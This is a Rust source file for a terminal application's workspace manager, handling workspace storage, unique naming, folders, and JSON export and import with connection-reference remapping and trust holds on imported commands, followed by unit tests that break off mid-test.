use std::sync::Mutex;
use termihub_core::util::quote_name::quote_name;

use anyhow::{Context, Result};
use tauri::{AppHandle, Runtime};

use super::config::{
    follow_connection_id_changes_in_groups, WorkspaceDefinition, WorkspaceExportData,
    WorkspaceExportEntry, WorkspaceExportResult, WorkspaceImportChoice, WorkspaceImportEntry,
    WorkspaceImportOptions, WorkspaceImportOutcome, WorkspaceImportResult, WorkspaceLayoutNode,
    WorkspaceStore, WorkspaceSummary, WorkspaceTabDef, WorkspaceTabGroupDef,
};
use super::connection_refs::{ConnectionRefMap, RefLookup};
use super::import_trust::{collect_untrusted_tabs, mark_groups_untrusted};
use super::settings::{ActiveWorkspaceInfo, WorkspaceSettings};
use super::storage::WorkspaceStorage;
use crate::connection::id_changes::ConnectionIdRemap;
use crate::connection::recovery::{RecoveryWarning, RecoveryWarningKind};
use crate::utils::errors::TerminalError;
use crate::utils::reorder::reorder_by_ids;
use termihub_core::util::list_folders::{self, ListFolder};

/// Central workspace manager: CRUD for workspace definitions.
pub struct WorkspaceManager {
    store: Mutex<WorkspaceStore>,
    storage: WorkspaceStorage,
    recovery_warnings: Mutex<Vec<RecoveryWarning>>,
    /// Id of the workspace whose settings overrides are currently in effect.
    /// Set by the frontend when a workspace is launched/saved and
    /// cleared when it is deleted. Persisted in the last session (#3517), not
    /// here, and re-activated from it at startup.
    active_id: Mutex<Option<String>>,
}

/// What a workspace name is compared by (#8984): trimmed and
/// case-insensitive, the frontend's rule in `app/src/utils/workspaceName.ts`.
/// Two workspaces whose names have the same key are a clash.
fn workspace_name_key(name: &str) -> String {
    name.trim().to_lowercase()
}

/// Whether a workspace of `workspaces` other than `except_id` already has
/// `name` (compared by [`workspace_name_key`]). An empty name never clashes.
fn name_taken(workspaces: &[WorkspaceDefinition], name: &str, except_id: Option<&str>) -> bool {
    let key = workspace_name_key(name);
    !key.is_empty()
        && workspaces
            .iter()
            .any(|ws| Some(ws.id.as_str()) != except_id && workspace_name_key(&ws.name) == key)
}

/// `base` when no workspace of `workspaces` has it, else the first free
/// "`base` (n)" from n = 2 (#8954, #8984).
fn first_free_name(workspaces: &[WorkspaceDefinition], base: &str) -> String {
    if !name_taken(workspaces, base, None) {
        return base.to_string();
    }
    (2..)
        .map(|n| format!("{base} ({n})"))
        .find(|candidate| !name_taken(workspaces, candidate, None))
        .unwrap_or_else(|| base.to_string())
}

/// Normalize a definition's settings overrides before storing: validate them
/// and drop an all-empty record so it is not persisted.
fn normalize_settings(definition: &mut WorkspaceDefinition) -> Result<(), TerminalError> {
    if let Some(settings) = &definition.settings {
        settings.validate().map_err(TerminalError::WorkspaceError)?;
        if settings.is_empty() {
            definition.settings = None;
        }
    }
    Ok(())
}

impl WorkspaceManager {
    /// An empty manager whose storage lives in `dir` (tests outside this module).
    #[cfg(test)]
    pub(crate) fn new_test(dir: &std::path::Path) -> Self {
        Self {
            store: Mutex::new(WorkspaceStore::default()),
            storage: WorkspaceStorage::new_test(dir),
            recovery_warnings: Mutex::new(Vec::new()),
            active_id: Mutex::new(None),
        }
    }

    /// Initialize from disk, with recovery on corruption.
    pub fn new<R: Runtime>(app_handle: &AppHandle<R>) -> Result<Self> {
        let storage =
            WorkspaceStorage::new(app_handle).context("Failed to initialize workspace storage")?;
        let mut result = storage
            .load_with_recovery()
            .context("Failed to load workspaces")?;
        // A hand-edited folder list cannot hide a workspace or loop (#9419).
        let data = &mut result.data;
        list_folders::repair_loaded(&mut data.folders, &mut data.workspaces);

        Ok(Self {
            store: Mutex::new(result.data),
            storage,
            recovery_warnings: Mutex::new(result.warnings),
            active_id: Mutex::new(None),
        })
    }

    /// A manager backed by a file in `dir`. Test-only; production uses `new()`.
    #[cfg(test)]
    pub(crate) fn new_for_test(dir: &std::path::Path) -> Self {
        let storage = WorkspaceStorage::new_test(dir);
        let mut store = storage
            .load_with_recovery()
            .map(|r| r.data)
            .unwrap_or_default();
        list_folders::repair_loaded(&mut store.folders, &mut store.workspaces);
        Self {
            store: Mutex::new(store),
            storage,
            recovery_warnings: Mutex::new(Vec::new()),
            active_id: Mutex::new(None),
        }
    }

    /// Mark `id` as the active workspace whose overrides apply to new sessions
    /// (`None` clears it). An unknown id is rejected.
    pub fn set_active_workspace(&self, id: Option<String>) -> Result<(), TerminalError> {
        if let Some(id) = &id {
            let store = self
                .store
                .lock()
                .map_err(|e| TerminalError::WorkspaceError(e.to_string()))?;
            if !store.workspaces.iter().any(|ws| &ws.id == id) {
                return Err(TerminalError::WorkspaceError(format!(
                    "Workspace not found: {id}"
                )));
            }
        }
        let mut active = self
            .active_id
            .lock()
            .map_err(|e| TerminalError::WorkspaceError(e.to_string()))?;
        *active = id;
        Ok(())
    }

    /// The active workspace (id, name, overrides), if one is active.
    pub fn active_workspace_info(&self) -> Option<ActiveWorkspaceInfo> {
        let active = self.active_id.lock().ok()?.clone()?;
        let store = self.store.lock().ok()?;
        store
            .workspaces
            .iter()
            .find(|ws| ws.id == active)
            .map(|ws| ActiveWorkspaceInfo {
                id: ws.id.clone(),
                name: ws.name.clone(),
                settings: ws.settings.clone(),
            })
    }

    /// Id of the active workspace, if one is active.
    pub fn active_id(&self) -> Option<String> {
        self.active_id.lock().ok()?.clone()
    }

    /// Whether `id` is the active workspace.
    pub fn is_active(&self, id: &str) -> bool {
        self.active_id
            .lock()
            .map(|a| a.as_deref() == Some(id))
            .unwrap_or(false)
    }

    /// The settings overrides of the active workspace, if one is active and it
    /// carries any. Read at session-creation time so an edit to the active
    /// workspace applies to the next new session without a relaunch.
    pub fn active_settings(&self) -> Option<WorkspaceSettings> {
        self.active_workspace_info()?.settings
    }

    /// Take ownership of any recovery warnings (only the first call returns them).
    pub fn take_recovery_warnings(&self) -> Vec<RecoveryWarning> {
        self.recovery_warnings
            .lock()
            .map(|mut w| std::mem::take(&mut *w))
            .unwrap_or_default()
    }

    /// Get workspace summaries for sidebar listing.
    pub fn get_workspaces(&self) -> Result<Vec<WorkspaceSummary>, TerminalError> {
        let store = self
            .store
            .lock()
            .map_err(|e| TerminalError::WorkspaceError(e.to_string()))?;
        Ok(store.workspaces.iter().map(|ws| ws.to_summary()).collect())
    }

    /// Load a full workspace definition by ID.
    pub fn load_workspace(&self, id: &str) -> Result<WorkspaceDefinition, TerminalError> {
        let store = self
            .store
            .lock()
            .map_err(|e| TerminalError::WorkspaceError(e.to_string()))?;
        store
            .workspaces
            .iter()
            .find(|ws| ws.id == id)
            .cloned()
            .ok_or_else(|| TerminalError::WorkspaceError(format!("Workspace not found: {id}")))
    }

    /// Save (add or update) a workspace definition.
    ///
    /// Workspace names are unique (#8984), compared trimmed and
    /// case-insensitively: a new workspace, or a rename, to a name another
    /// workspace has is refused, so a caller that bypasses the UI (the CLI,
    /// the test bridge, an older window) cannot store a duplicate. An update
    /// that keeps its workspace's name is always accepted, so two workspaces
    /// that already share a name from before this rule can still be edited.
    pub fn save_workspace(&self, mut definition: WorkspaceDefinition) -> Result<(), TerminalError> {
        normalize_settings(&mut definition)?;
        let mut store = self
            .store
            .lock()
            .map_err(|e| TerminalError::WorkspaceError(e.to_string()))?;

        let keeps_its_name = store.workspaces.iter().any(|ws| {
            ws.id == definition.id
                && workspace_name_key(&ws.name) == workspace_name_key(&definition.name)
        });
        if !keeps_its_name && name_taken(&store.workspaces, &definition.name, Some(&definition.id))
        {
            return Err(TerminalError::WorkspaceError(format!(
                "A workspace named {} already exists.",
                quote_name(definition.name.trim())
            )));
        }

        if let Some(existing) = store
            .workspaces
            .iter_mut()
            .find(|ws| ws.id == definition.id)
        {
            // Only the folder intents move it (#9419): an edit keeps its folder.
            definition.folder_id = existing.folder_id.take();
            *existing = definition;
        } else {
            // A new workspace may name a folder; one that is gone is the top level.
            if definition
                .folder_id
                .as_deref()
                .is_some_and(|id| !store.folders.iter().any(|f| f.id == id))
            {
                definition.folder_id = None;
            }
            store.workspaces.push(definition);
        }

        self.storage
            .save(&store)
            .map_err(|e| TerminalError::WorkspaceError(e.to_string()))
    }

    /// Re-point every saved workspace's `connectionRef`s along `remap` (#3596),
    /// persisting the store only when a reference changed. The write is atomic
    /// and the in-memory store is updated only after it succeeded, so a failure
    /// leaves memory and disk in agreement. Returns whether anything changed.
    pub fn follow_connection_id_changes(
        &self,
        remap: &ConnectionIdRemap,
    ) -> Result<bool, TerminalError> {
        let mut store = self
            .store
            .lock()
            .map_err(|e| TerminalError::WorkspaceError(e.to_string()))?;
        let mut next = store.clone();
        let changed = next.workspaces.iter_mut().fold(false, |changed, ws| {
            follow_connection_id_changes_in_groups(&mut ws.tab_groups, remap) | changed
        });
        if !changed {
            return Ok(false);
        }
        self.storage
            .save(&next)
            .map_err(|e| TerminalError::WorkspaceError(e.to_string()))?;
        *store = next;
        Ok(true)
    }

    /// Put the workspaces in the order of `ids`, the order the user gave them
    /// in the sidebar (#7906), and persist it; see `reorder_by_ids`.
    pub fn reorder_workspaces(&self, ids: &[String]) -> Result<(), TerminalError> {
        let mut store = self
            .store
            .lock()
            .map_err(|e| TerminalError::WorkspaceError(e.to_string()))?;
        let mut next = store.clone();
        if !reorder_by_ids(&mut next.workspaces, ids, |ws| ws.id.as_str()) {
            return Ok(());
        }
        self.storage
            .save(&next)
            .map_err(|e| TerminalError::WorkspaceError(e.to_string()))?;
        *store = next;
        Ok(())
    }

    /// The folders of the Workspaces list (#9419), in sibling order.
    pub fn folders(&self) -> Result<Vec<ListFolder>, TerminalError> {
        let store = self
            .store
            .lock()
            .map_err(|e| TerminalError::WorkspaceError(e.to_string()))?;
        Ok(store.folders.clone())
    }

    /// Store the whole folder list (#9419): created, renamed, moved, sorted or
    /// opened and closed folders. A list that does not hold together is refused
    /// with the reason; a workspace whose folder is no longer in it moves to
    /// the top level.
    pub fn save_folders(&self, folders: Vec<ListFolder>) -> Result<(), TerminalError> {
        self.update_store(|next| {
            list_folders::replace_folders(&mut next.folders, &mut next.workspaces, folders)
                .map(|()| true)
        })
    }

    /// Delete a folder; its workspaces and subfolders move to its parent (#9419).
    pub fn delete_folder(&self, folder_id: &str) -> Result<(), TerminalError> {
        self.update_store(|next| {
            list_folders::delete_folder(&mut next.folders, &mut next.workspaces, folder_id)
                .map(|()| true)
        })
    }

    /// Put workspaces into a folder (`None` = the top level) (#9419).
    pub fn move_to_folder(
        &self,
        ids: &[String],
        folder_id: Option<&str>,
    ) -> Result<(), TerminalError> {
        self.update_store(|next| {
            list_folders::move_to_folder(&next.folders, &mut next.workspaces, ids, folder_id)
        })
    }

    /// Apply `change` to a copy of the store and persist it when it says it
    /// changed something; memory is updated only after the write succeeded.
    fn update_store(
        &self,
        change: impl FnOnce(&mut WorkspaceStore) -> Result<bool, String>,
    ) -> Result<(), TerminalError> {
        let mut store = self
            .store
            .lock()
            .map_err(|e| TerminalError::WorkspaceError(e.to_string()))?;
        let mut next = store.clone();
        if !change(&mut next).map_err(TerminalError::WorkspaceError)? {
            return Ok(());
        }
        self.storage
            .save(&next)
            .map_err(|e| TerminalError::WorkspaceError(e.to_string()))?;
        *store = next;
        Ok(())
    }

    /// Delete a workspace by ID.
    pub fn delete_workspace(&self, id: &str) -> Result<(), TerminalError> {
        let mut store = self
            .store
            .lock()
            .map_err(|e| TerminalError::WorkspaceError(e.to_string()))?;

        let len_before = store.workspaces.len();
        store.workspaces.retain(|ws| ws.id != id);

        if store.workspaces.len() == len_before {
            return Err(TerminalError::WorkspaceError(format!(
                "Workspace not found: {id}"
            )));
        }
        if let Ok(mut active) = self.active_id.lock() {
            if active.as_deref() == Some(id) {
                *active = None;
            }
        }

        self.storage
            .save(&store)
            .map_err(|e| TerminalError::WorkspaceError(e.to_string()))
    }

    /// Duplicate a workspace by ID, returning the new workspace's ID.
    pub fn duplicate_workspace(&self, id: &str) -> Result<String, TerminalError> {
        let mut store = self
            .store
            .lock()
            .map_err(|e| TerminalError::WorkspaceError(e.to_string()))?;

        let original = store
            .workspaces
            .iter()
            .find(|ws| ws.id == id)
            .cloned()
            .ok_or_else(|| TerminalError::WorkspaceError(format!("Workspace not found: {id}")))?;

        let new_id = format!(
            "ws-{}-{}",
            chrono::Utc::now().timestamp_millis(),
            &uuid::Uuid::new_v4().to_string()[..6]
        );

        let duplicate = WorkspaceDefinition {
            id: new_id.clone(),
            name: first_free_name(&store.workspaces, &format!("Copy of {}", original.name)),
            description: original.description,
            tab_groups: original.tab_groups,
            windows: original.windows,
            settings: original.settings,
            // The copy sits beside the original (#9419).
            folder_id: original.folder_id,
        };

        store.workspaces.push(duplicate);

        self.storage
            .save(&store)
            .map_err(|e| TerminalError::WorkspaceError(e.to_string()))?;

        Ok(new_id)
    }

    /// Export all workspaces as portable JSON.
    /// Connection IDs are replaced with connection names for portability.
    ///
    /// An id that `id_to_name` marks ambiguous (held by several connection
    /// files, #3625) is exported verbatim — it has no portable name — and a
    /// warning naming the workspace and the colliding files is returned.
    #[cfg(test)]
    pub fn export_json(
        &self,
        id_to_name: &ConnectionRefMap,
    ) -> Result<WorkspaceExportResult, TerminalError> {
        self.export_json_selected(id_to_name, None)
    }

    /// Export the workspaces of `workspace_ids` (#8203), in the store's order,
    /// as [`Self::export_json`] does for all of them; `None` exports every
    /// workspace. An id that names no workspace is ignored.
    pub fn export_json_selected(
        &self,
        id_to_name: &ConnectionRefMap,
        workspace_ids: Option<&[String]>,
    ) -> Result<WorkspaceExportResult, TerminalError> {
        let store = self
            .store
            .lock()
            .map_err(|e| TerminalError::WorkspaceError(e.to_string()))?;

        let mut warnings: Vec<String> = Vec::new();
        let entries: Vec<WorkspaceExportEntry> = store
            .workspaces
            .iter()
            .filter(|ws| workspace_ids.is_none_or(|ids| ids.contains(&ws.id)))
            .map(|ws| {
                let mut ambiguous: Vec<(String, String)> = Vec::new();
                let entry = WorkspaceExportEntry {
                    name: ws.name.clone(),
                    description: ws.description.clone(),
                    tab_groups: ws
                        .tab_groups
                        .iter()
                        .map(|g| WorkspaceTabGroupDef {
                            name: g.name.clone(),
                            color: g.color.clone(),
                            layout: replace_connection_ids_with_names(
                                &g.layout,
                                id_to_name,
                                &mut ambiguous,
                            ),
                            window_id: g.window_id.clone(),
                            active: g.active,
                            active_panel_index: g.active_panel_index,
                        })
                        .collect(),
                    windows: ws.windows.clone(),
                    settings: ws.settings.clone(),
                    folder_path: list_folders::folder_path(&store.folders, ws.folder_id.as_deref()),
                };
                ambiguous.sort();
                ambiguous.dedup();
                for (id, sources) in ambiguous {
                    warnings.push(format!(
                        "Workspace {}: connection {id} exists in {sources}, so it \
                         has no unambiguous name and was exported by id. Rename or move one \
                         of them and export again for a portable reference.",
                        quote_name(&ws.name),
                        id = quote_name(&id)
                    ));
                }
                entry
            })
            .collect();

        let export = WorkspaceExportData {
            version: "1".to_string(),
            workspaces: entries,
        };

        let json = serde_json::to_string_pretty(&export)
            .map_err(|e| TerminalError::WorkspaceError(format!("Failed to serialize: {e}")))?;
        Ok(WorkspaceExportResult { json, warnings })
    }

    /// Import workspaces from portable JSON with the default options: every
    /// workspace is imported except those whose name is taken, which are
    /// skipped and reported (#8954). See [`Self::import_json_with`].
    #[cfg(test)]
    pub fn import_json(
        &self,
        json: &str,
        name_to_id: &ConnectionRefMap,
    ) -> Result<WorkspaceImportResult, TerminalError> {
        self.import_json_with(json, name_to_id, &WorkspaceImportOptions::default())
    }

    /// Import workspaces from portable JSON.
    /// Connection names are resolved back to IDs.
    ///
    /// A workspace whose name is already taken (here, or earlier in the same
    /// file) is a clash (#8954): by default it is skipped and reported in the
    /// result's entries, never dropped silently. `options.choices` decides per
    /// workspace, by file position: skip it, replace the same-name workspace
    /// (keeping that one's id) or keep both (the import becomes "Name (2)").
    /// With `options.dry_run` nothing is stored and no recovery warning is
    /// recorded: the result says what the import would do, for its preview.
    ///
    /// Returns a [`WorkspaceImportResult`] carrying the number of workspaces
    /// imported, what happened to each, and any non-fatal warnings (e.g.
    /// dangling connection references) so the caller can surface them.
    ///
    /// A name that `name_to_id` marks ambiguous (several connections carry it,
    /// #3625) is never guessed: the tab keeps the raw name and a warning is
    /// returned, like a dangling reference.
    pub fn import_json_with(
        &self,
        json: &str,
        name_to_id: &ConnectionRefMap,
        options: &WorkspaceImportOptions,
    ) -> Result<WorkspaceImportResult, TerminalError> {
        let data: WorkspaceExportData = serde_json::from_str(json)
            .map_err(|e| TerminalError::WorkspaceError(format!("Invalid import data: {e}")))?;

        let mut store = self
            .store
            .lock()
            .map_err(|e| TerminalError::WorkspaceError(e.to_string()))?;
        // Work on a copy: stored only when the save succeeded, never on a dry run.
        let mut next = store.clone();
        let before: Vec<(String, String)> = store
            .workspaces
            .iter()
            .map(|ws| (ws.name.clone(), ws.id.clone()))
            .collect();
        // A dry run must not leave recovery warnings behind.
        let scratch_warnings = Mutex::new(Vec::new());
        let recovery_warnings = if options.dry_run {
            &scratch_warnings
        } else {
            &self.recovery_warnings
        };

        // Resolve legacy plugin connection-type ids in imported inline tab
        // configs (#3343), as the `workspaces.json` load pass does.
        let resolver = self.storage.legacy_type_resolver();

        let mut count = 0;
        let mut warnings: Vec<String> = Vec::new();
        let mut untrusted_tabs = Vec::new();
        let mut entries = Vec::with_capacity(data.workspaces.len());
        let new_workspace_id = || {
            format!(
                "ws-{}-{}",
                chrono::Utc::now().timestamp_millis(),
                &uuid::Uuid::new_v4().to_string()[..6]
            )
        };
        let new_folder_id = || format!("workspace-folder-{}", uuid::Uuid::new_v4());
        for (index, entry) in data.workspaces.into_iter().enumerate() {
            let choice = options.choices.get(index).copied().unwrap_or_default();
            // A clash is the frontend's rule (#8984): trimmed, case-insensitive.
            let key = workspace_name_key(&entry.name);
            let taken = next
                .workspaces
                .iter()
                .position(|ws| !key.is_empty() && workspace_name_key(&ws.name) == key);
            let existing_id = before
                .iter()
                .find(|(name, _)| !key.is_empty() && workspace_name_key(name) == key)
                .map(|(_, id)| id.clone());

            let skip = match (choice, taken) {
                (WorkspaceImportChoice::Skip, _) => true,
                // A clash is skipped unless the user chose what to do with it.
                (WorkspaceImportChoice::Import, Some(_)) => true,
                _ => false,
            };
            if skip {
                entries.push(WorkspaceImportEntry {
                    imported_name: entry.name.clone(),
                    name: entry.name,
                    outcome: WorkspaceImportOutcome::Skipped,
                    clash: taken.is_some(),
                    existing_id,
                    id: None,
                    tab_count: 0,
                    unlinked_connections: 0,
                    held_tabs: 0,
                });
                continue;
            }

            let (id, imported_name, outcome) = match (choice, taken) {
                (WorkspaceImportChoice::Replace, Some(at)) => (
                    next.workspaces[at].id.clone(),
                    entry.name.clone(),
                    WorkspaceImportOutcome::Replaced,
                ),
                (_, Some(_)) => {
                    // Keep both: the first free "Name (n)".
                    let renamed = first_free_name(&next.workspaces, &entry.name);
                    (new_workspace_id(), renamed, WorkspaceImportOutcome::Renamed)
                }
                (_, None) => (
                    new_workspace_id(),
                    entry.name.clone(),
                    WorkspaceImportOutcome::Imported,
                ),
            };
            let file_name = entry.name;
            // A replaced workspace without a folder in the file keeps its own.
            let kept_folder = match (outcome, taken) {
                (WorkspaceImportOutcome::Replaced, Some(at)) if entry.folder_path.is_empty() => {
                    next.workspaces[at].folder_id.clone()
                }
                _ => None,
            };

            let mut unresolved = UnresolvedRefs::default();
            let mut definition = WorkspaceDefinition {
                id: id.clone(),
                name: imported_name.clone(),
                description: entry.description,
                tab_groups: entry
                    .tab_groups
                    .into_iter()
                    .map(|g| WorkspaceTabGroupDef {
                        name: g.name,
                        color: g.color,
                        layout: resolve_connection_names_to_ids(
                            &g.layout,
                            name_to_id,
                            &mut unresolved,
                        ),
                        window_id: g.window_id,
                        active: g.active,
                        active_panel_index: g.active_panel_index,
                    })
                    .collect(),
                windows: entry.windows,
                settings: entry.settings,
                // Back into the folder it had, made here when missing (#9419).
                folder_id: list_folders::ensure_folder_path(
                    &mut next.folders,
                    &entry.folder_path,
                    new_folder_id,
                ),
            };
            if kept_folder.is_some() {
                definition.folder_id = kept_folder;
            }
            if normalize_settings(&mut definition).is_err() {
                // An imported file is untrusted input: keep the layout, drop only
                // the invalid settings overrides, and tell the user.
                definition.settings = None;
                warnings.push(format!(
                    "Workspace {}: its settings overrides were invalid and were not imported",
                    quote_name(&definition.name)
                ));
            }
            // An imported file must not decide what runs (#4434): hold every
            // command and inline connection config until confirmed here.
            mark_groups_untrusted(&mut definition.tab_groups);
            if let Some(resolver) = &resolver {
                let what = format!("imported workspace {}", quote_name(&definition.name));
                crate::connection::plugin_type_ids::migrate_tab_groups(
                    &mut definition.tab_groups,
                    resolver,
                    &what,
                );
            }

            // Surface any dangling connection references instead of silently
            // keeping them. The tab and its raw ref are preserved above;
            // here we record a warning (both into the recovery-warning list and
            // in the returned result) so the user learns the workspace is
            // partially broken. Never auto-delete the tab or the reference.
            let ws_warnings =
                record_dangling_ref_warnings(&definition.name, unresolved, recovery_warnings);
            let unlinked_connections = ws_warnings.len();
            warnings.extend(ws_warnings);
            let held = collect_untrusted_tabs(&id, &definition.name, &definition.tab_groups);
            entries.push(WorkspaceImportEntry {
                name: file_name,
                imported_name,
                outcome,
                clash: taken.is_some(),
                existing_id,
                id: Some(id),
                tab_count: definition.to_summary().connection_count,
                unlinked_connections,
                held_tabs: held.len(),
            });
            untrusted_tabs.extend(held);

            match (outcome, taken) {
                (WorkspaceImportOutcome::Replaced, Some(at)) => next.workspaces[at] = definition,
                _ => next.workspaces.push(definition),
            }
            count += 1;
        }

        if !options.dry_run {
            self.storage
                .save(&next)
                .map_err(|e| TerminalError::WorkspaceError(e.to_string()))?;
            *store = next;
        }

        Ok(WorkspaceImportResult {
            imported_count: count,
            warnings,
            untrusted_tabs,
            entries,
        })
    }
}

/// Record a recovery-style warning for each connection name that a workspace
/// referenced but that no longer resolves to a known connection.
///
/// De-duplicates the names, logs each one (so it is visible at runtime), and
/// appends a [`RecoveryWarning`] to the manager's warning list — reusing the same
/// machinery that reports corrupt/recovered stores elsewhere. The referencing tab
/// is intentionally left untouched; this only surfaces the dangling reference.
///
/// Returns the human-readable warning messages so the import path can also hand
/// them back to the caller (and, ultimately, the UI) rather than only recording
/// them server-side.
fn record_dangling_ref_warnings(
    workspace_name: &str,
    unresolved: UnresolvedRefs,
    recovery_warnings: &Mutex<Vec<RecoveryWarning>>,
) -> Vec<String> {
    let UnresolvedRefs {
        mut missing,
        mut ambiguous,
    } = unresolved;
    if missing.is_empty() && ambiguous.is_empty() {
        return Vec::new();
    }
    missing.sort();
    missing.dedup();
    ambiguous.sort();
    ambiguous.dedup();

    let mut messages: Vec<String> = Vec::with_capacity(missing.len() + ambiguous.len());
    for name in missing.iter() {
        tracing::warn!(
            workspace = %workspace_name,
            connection = %name,
            "imported workspace references a connection that no longer exists; \
             the tab was kept but will not connect until the connection is restored"
        );
        messages.push(format!(
            "Workspace {workspace_name} references connection {name}, \
             which no longer exists. The tab was kept but will not connect \
             until the connection is restored.",
            workspace_name = quote_name(&workspace_name),
            name = quote_name(&name)
        ));
    }
    for (name, sources) in ambiguous.iter() {
        tracing::warn!(
            workspace = %workspace_name,
            connection = %name,
            "imported workspace references a connection name that several connections \
             carry; the tab was kept unlinked rather than guessing"
        );
        messages.push(format!(
            "Workspace {workspace_name} references connection {name}, \
             which matches several connections (in {sources}). The tab was kept but \
             not linked to any of them; rename one so the name is unique and import \
             again, or re-bind the tab.",
            workspace_name = quote_name(&workspace_name),
            name = quote_name(&name)
        ));
    }

    // Also record into the shared recovery-warning list (best-effort; a poisoned
    // lock must not drop the messages already destined for the caller).
    if let Ok(mut warnings) = recovery_warnings.lock() {
        for message in messages.iter() {
            warnings.push(RecoveryWarning {
                kind: RecoveryWarningKind::Recovered,
                backup_path: None,
                file_name: "workspaces.json".to_string(),
                message: message.clone(),
                details: None,
            });
        }
    }

    messages
}

/// Connection references an import could not bind to an id.
#[derive(Debug, Default)]
struct UnresolvedRefs {
    /// Names no connection carries.
    missing: Vec<String>,
    /// Names several connections carry, with the files they live in (#3625).
    ambiguous: Vec<(String, String)>,
}

/// Replace connection ref IDs with connection names for export.
///
/// An unknown id is kept verbatim. An ambiguous id is kept verbatim too and
/// recorded in `ambiguous` (with the colliding files) so the export can warn.
fn replace_connection_ids_with_names(
    layout: &WorkspaceLayoutNode,
    id_to_name: &ConnectionRefMap,
    ambiguous: &mut Vec<(String, String)>,
) -> WorkspaceLayoutNode {
    match layout {
        WorkspaceLayoutNode::Leaf {
            tabs,
            active_tab_index,
        } => WorkspaceLayoutNode::Leaf {
            active_tab_index: *active_tab_index,
            tabs: tabs
                .iter()
                .map(|tab| WorkspaceTabDef {
                    connection_ref: tab.connection_ref.as_ref().map(|id| {
                        match id_to_name.lookup(id) {
                            RefLookup::Mapped(name) => name.to_string(),
                            RefLookup::Ambiguous { sources } => {
                                ambiguous.push((id.clone(), sources.to_string()));
                                id.clone()
                            }
                            RefLookup::Unknown => id.clone(),
                        }
                    }),
                    ..tab.clone()
                })
                .collect(),
        },
        WorkspaceLayoutNode::Split {
            direction,
            children,
            sizes,
        } => WorkspaceLayoutNode::Split {
            direction: direction.clone(),
            children: children
                .iter()
                .map(|c| replace_connection_ids_with_names(c, id_to_name, ambiguous))
                .collect(),
            sizes: sizes.clone(),
        },
    }
}

/// Resolve connection names back to IDs for import.
///
/// A name that does not resolve to a known connection is **kept verbatim** (no
/// data is dropped) and its name is recorded in `unresolved` so the caller can
/// surface a warning instead of silently swallowing the dangling reference.
/// A name several connections carry is kept verbatim the same way
/// and recorded as ambiguous — never bound to one of them (#3625).
fn resolve_connection_names_to_ids(
    layout: &WorkspaceLayoutNode,
    name_to_id: &ConnectionRefMap,
    unresolved: &mut UnresolvedRefs,
) -> WorkspaceLayoutNode {
    match layout {
        WorkspaceLayoutNode::Leaf {
            tabs,
            active_tab_index,
        } => WorkspaceLayoutNode::Leaf {
            active_tab_index: *active_tab_index,
            tabs: tabs
                .iter()
                .map(|tab| WorkspaceTabDef {
                    connection_ref: tab.connection_ref.as_ref().map(|name| {
                        match name_to_id.lookup(name) {
                            RefLookup::Mapped(id) => id.to_string(),
                            // Preserve the raw name — the tab is never dropped —
                            // but record it so the import can warn about it.
                            RefLookup::Ambiguous { sources } => {
                                unresolved
                                    .ambiguous
                                    .push((name.clone(), sources.to_string()));
                                name.clone()
                            }
                            RefLookup::Unknown => {
                                unresolved.missing.push(name.clone());
                                name.clone()
                            }
                        }
                    }),
                    ..tab.clone()
                })
                .collect(),
        },
        WorkspaceLayoutNode::Split {
            direction,
            children,
            sizes,
        } => WorkspaceLayoutNode::Split {
            direction: direction.clone(),
            children: children
                .iter()
                .map(|c| resolve_connection_names_to_ids(c, name_to_id, unresolved))
                .collect(),
            sizes: sizes.clone(),
        },
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::workspace::config::{SplitDirection, WorkspaceLayoutNode, WorkspaceTabDef};
    use crate::workspace::storage::WorkspaceStorage;
    use std::collections::HashMap;
    use tempfile::TempDir;

    fn create_test_manager(dir: &TempDir) -> WorkspaceManager {
        let storage = WorkspaceStorage::new_test(dir.path());
        let store = WorkspaceStore::default();
        WorkspaceManager {
            store: Mutex::new(store),
            storage,
            recovery_warnings: Mutex::new(Vec::new()),
            active_id: Mutex::new(None),
        }
    }

    fn with_settings(
        mut def: WorkspaceDefinition,
        settings: WorkspaceSettings,
    ) -> WorkspaceDefinition {
        def.settings = Some(settings);
        def
    }

    fn env(key: &str, value: &str) -> crate::workspace::settings::WorkspaceEnvVar {
        crate::workspace::settings::WorkspaceEnvVar {
            key: key.to_string(),
            value: value.to_string(),
        }
    }

    #[test]
    fn reorder_persists_the_users_order() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        for (id, name) in [("w1", "One"), ("w2", "Two"), ("w3", "Three")] {
            mgr.save_workspace(sample_definition(id, name)).unwrap();
        }
        mgr.reorder_workspaces(&["w3".to_string(), "w1".to_string(), "w2".to_string()])
            .unwrap();
        mgr.save_workspace(sample_definition("w4", "Four")).unwrap();

        let ids: Vec<String> = mgr
            .get_workspaces()
            .unwrap()
            .into_iter()
            .map(|w| w.id)
            .collect();
        assert_eq!(ids, ["w3", "w1", "w2", "w4"]);
        // Stored on disk in that order, so it survives a restart.
        let stored = WorkspaceStorage::new_test(dir.path())
            .load_with_recovery()
            .unwrap()
            .data;
        let stored: Vec<&str> = stored.workspaces.iter().map(|w| w.id.as_str()).collect();
        assert_eq!(stored, ["w3", "w1", "w2", "w4"]);
    }

    #[test]
    fn save_rejects_invalid_settings() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        let def = with_settings(
            sample_definition("ws-1", "Bad"),
            WorkspaceSettings {
                env_vars: vec![env("1BAD", "x")],
                ..Default::default()
            },
        );
        assert!(mgr.save_workspace(def).is_err());
        assert!(mgr.get_workspaces().unwrap().is_empty());
    }

    #[test]
    fn save_drops_empty_settings_record() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        let def = with_settings(
            sample_definition("ws-1", "Empty"),
            WorkspaceSettings::default(),
        );
        mgr.save_workspace(def).unwrap();
        assert!(mgr.load_workspace("ws-1").unwrap().settings.is_none());
    }

    #[test]
    fn active_settings_follow_active_workspace() {
        let dir = TempDir::new().unwrap();
        let mgr = create_test_manager(&dir);
        let settings = WorkspaceSettings {
            default_working_directory: Some("/srv".into()),
            ..Default::default()
        };
        mgr.save_workspace(with_settings(
            sample_definition("ws-1", "A"),
            settings.clone(),
        ))
        .unwrap();
        mgr.save_workspace(sample_definition("ws-2", "B")).unwrap();

        assert!(mgr.active_settings().is_none(), "nothing active initially");
        mgr.set_active_workspace(Some("ws-1".into())).unwrap();
        assert_eq!(mgr.active_settings(), Some(settings));

        // Editing the active workspace is seen by the next lookup (no relaunch).
        let edited = WorkspaceSettings {
            default_working_directory: Some("/other".into()),
            ..Default::default()
        };
